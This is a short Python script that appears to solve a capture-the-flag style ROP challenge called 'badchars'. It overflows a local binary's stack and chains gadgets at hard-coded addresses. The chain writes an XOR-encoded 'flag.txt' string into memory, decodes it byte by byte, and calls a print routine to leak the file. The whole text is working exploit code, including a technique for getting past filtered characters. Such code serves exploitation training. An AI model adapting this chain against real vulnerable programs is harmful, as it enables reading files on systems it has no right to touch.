import subprocess

proc = subprocess.Popen(['./badchars'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./badchars --ex \'attach {proc.pid}\' --ex \'b *0x40069c\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400634\' --ex \'b *0x400628\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def get_write_8_bytes(target, data, xorkey):
    write_payload = long(0x40069c) # pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
    write_payload += bytearray.fromhex(data)
    write_payload += long(target)
    write_payload += b'\x11'*16 # 2 long pad
    write_payload += long(0x400634)       # mov qword ptr [r13], r12 ; ret

    # decrypt the string
    for i in range(8):
        decrypt_address = i + target
        write_payload += long(0x4006a0) # pop r14, pop r15, ret
        write_payload += long(xorkey)
        write_payload += long(decrypt_address)
        write_payload += long(0x400628) # xor byte ptr [r15], r14b ; ret 

    return write_payload

def xor_str(str, key):
    xorred = ""
    for character in str:
        xorred += chr(ord(character) ^ key)
    return xorred

payload = b'A' * 40
payload += get_write_8_bytes(0x601038, xor_str('flag.txt', 0x37).encode(encoding="ascii").hex(), 0x37)

payload += long(0x4006a3) # pop rdi, ret
payload += long(0x601038) # string address
payload += long(0x400620) # jump to the call instruction for printing

print(payload)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

